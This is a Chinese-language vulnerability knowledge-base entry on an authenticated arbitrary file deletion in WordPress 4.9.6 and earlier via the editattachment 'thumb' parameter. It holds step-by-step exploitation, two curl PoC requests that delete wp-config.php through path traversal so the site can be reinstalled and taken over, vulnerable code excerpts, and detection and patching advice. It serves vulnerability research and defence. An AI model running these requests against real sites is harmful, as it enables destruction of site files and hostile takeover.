---
id: web-php-wordpress-editattachment-thumb-post-param-unlink-file-delete
title: WordPress <= 4.9.6 任意文件删除：editattachment 直接把 $_POST['thumb'] 写进附件 meta，删附件时 wp_delete_attachment 用它拼路径 unlink，删 wp-config.php 后重装接管
type: scenario
domain: web
path: web/php
technique: wordpress-editattachment-thumb-unlink-arbitrary-file-delete
tags:
- wordpress
- php
- arbitrary-file-delete
- path-traversal
- unlink
- postmeta
- authenticated
- reinstall
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: WordPress <= 4.9.6（原文标题与正文标记：影响最新版 4.9.6）
verification:
  verified_by: verifier-V1453
  verified_at: '2026-12-21T04:12:02+08:00'
  notes: 已对照原文与 8 张截图核对：wp_delete_attachment 的 thumb→str_replace/path_join/unlink 与 wp-admin/post.php editattachment 的 $newmeta['thumb']=$_POST['thumb'] 代码摘录一致；PoC 两步 curl（editattachment 设 thumb=../../../../wp-config.php → action=delete）与原文一致；affected_versions 来自原文标题『Wordpress <= 4.9.6』与正文『影响最新版 4.9.6』，保留；--force dedup_review 核对：候选卡 web-php-wordpress-edit-post-meta-attached-file-arbitrary-delete 入口为 edit_post meta_input、版本标 <4.9.9/<5.0.1 且无完整 PoC，与本卡 editattachment 顶层 thumb 入口/版本/PoC 不同，append_scenario 理由成立；未在在线环境复跑。
url: /docs/web/php/web-php-wordpress-editattachment-thumb-post-param-unlink-file-delete/
draft: false
kb_aliases:
- WordPress editattachment 任意文件删除
- thumb 参数 任意文件删除
- wp_delete_attachment thumb unlink
- WordPress 4.9.6 任意文件删除
- 删除 wp-config.php 重装
---

## 一句话结论

WordPress 的 `wp_delete_attachment()` 删除附件时会把数据库里的 `$meta['thumb']` 直接拼进路径做 `@unlink()`；而 `wp-admin/post.php` 的 `editattachment` 动作把 `$_POST['thumb']` 原样存入附件 metadata——登录后台的用户上传图片后，先 `POST action=editattachment&thumb=../../../../wp-config.php` 改掉 thumb，再 `POST action=delete` 删附件，即可 unlink 任意文件（如 wp-config.php），站点回到安装向导，可被重新安装接管。

## 原理

- **危险 sink（wp-includes/post.php 的 wp_delete_attachment）**：取 `$meta = wp_get_attachment_metadata($post_id)`，若 `$meta['thumb']` 非空且没有其他附件使用它，则 `$thumbfile = str_replace(basename($file), $meta['thumb'], $file); $thumbfile = apply_filters('wp_delete_file', $thumbfile); @unlink(path_join($uploadpath['basedir'], $thumbfile));`——`$meta['thumb']` 来自数据库，代码未检查其内容就带进 unlink，`../` 穿越未被过滤，`path_join` 只拼接不归一化。
- **可控入口（wp-admin/post.php 的 case 'editattachment'）**：`check_admin_referer('update-post_' . $post_id)` 之后 `$newmeta = wp_get_attachment_metadata($post_id, true); $newmeta['thumb'] = $_POST['thumb']; wp_update_attachment_metadata($post_id, $newmeta);`——`$_POST['thumb']` 未经任何过滤直接落库，使 `$meta['thumb']` 可控。
- **为什么成立**：文件名穿越在下游删除组件被信任（meta 由上一环节写入而不校验），`thumb` 既被当作文件名又不限于 uploads 目录，拼接 `../../../../wp-config.php` 后 unlink 由文件系统解析穿越；删掉 wp-config.php 会让 WordPress 认为尚未安装，进入安装页面，攻击者可重装（可指定自己的数据库/建管理员）从而接管站点或执行 PHP。

## 触发条件

- WordPress <= 4.9.6（文章发表时最新版仍受影响），攻击者能以作者及以上权限登录后台并上传/编辑媒体。
- Web 进程对目标文件（如 wp-config.php）有删除权限（通常属站点用户）。
- 站点未对作者关闭媒体上传/附件编辑。

## 利用步骤

1. 登录 wp-admin，访问 `/wp-admin/upload.php` 添加媒体（上传任意图片），记住附件 ID（文章例：post=4）。
2. 访问 `/wp-admin/post.php?post=<id>&action=edit`，在页面源码中找到 `_wpnonce`。
3. 发送请求设置 thumb：
   `POST /wp-admin/post.php?post=<id>`，body：`action=editattachment&_wpnonce=<nonce>&thumb=../../../../wp-config.php`
4. 回页面源码找到另一个 `_wpnonce`（删除用），发送：
   `POST /wp-admin/post.php?post=<id>`，body：`action=delete&_wpnonce=<nonce>`
5. 刷新站点 → 出现 WordPress 安装向导（wp-config.php 已被删） → 重新安装接管。

## PoC

```bash
# 1) 上传图片后，编辑附件页获取 _wpnonce
#    GET /wp-admin/post.php?post=4&action=edit   （从 HTML 源码取 _wpnonce）

# 2) 把 thumb 设成穿越路径
curl -v 'http://<target>/wp-admin/post.php?post=4' -H 'Cookie: <admin-cookie>' \
  -d 'action=editattachment&_wpnonce=<update_nonce>&thumb=../../../../wp-config.php'

# 3) 删除该附件，触发 wp_delete_attachment -> unlink
curl -v 'http://<target>/wp-admin/post.php?post=4' -H 'Cookie: <admin-cookie>' \
  -d 'action=delete&_wpnonce=<delete_nonce>'
```

```php
// 关键漏洞代码（原文摘录）
// wp-includes/post.php  wp_delete_attachment()
if ( ! empty($meta['thumb']) ) {
    $thumbfile = str_replace(basename($file), $meta['thumb'], $file);
    $thumbfile = apply_filters( 'wp_delete_file', $thumbfile );
    @ unlink( path_join($uploadpath['basedir'], $thumbfile) );
}
// wp-admin/post.php  case 'editattachment':
$newmeta = wp_get_attachment_metadata( $post_id, true );
$newmeta['thumb'] = $_POST['thumb'];
wp_update_attachment_metadata( $post_id, $newmeta );
```

## 变体与关联

- 同一 sink（wp_delete_attachment 用受控的 `_wp_attached_file` / `_wp_attachment_metadata['thumb']` 拼路径 unlink）的另一入口：edit_post 的 meta_input 任意 meta 写入，见 `web-php-wordpress-edit-post-meta-attached-file-arbitrary-delete`（其版本范围更宽、入口不同）。
- 其它 CMS 的「后台可控文件名 + unlink」任意文件删除（如 web-php-wordpress-woocommerce-remove-log-handle-path-traversal-unlink 等）同属此模式。

## 检测与防御

- 升级到已修复版本（4.9.6 之后版本已修复该漏洞）；限制低权限用户媒体/附件编辑能力。
- 对 `thumb` / `_wp_attached_file` / `_wp_attachment_metadata` 的写入做白名单与路径校验，删除时校验 thumb 必须位于 uploads 目录内（basename + 归一化）。
- 检测：审计 `action=editattachment` 请求中 `thumb` 含 `../`、绝对路径或敏感文件名；监控 wp-config.php 消失/站点出现安装向导；对 wp-config.php 做完整性监控与只读保护。
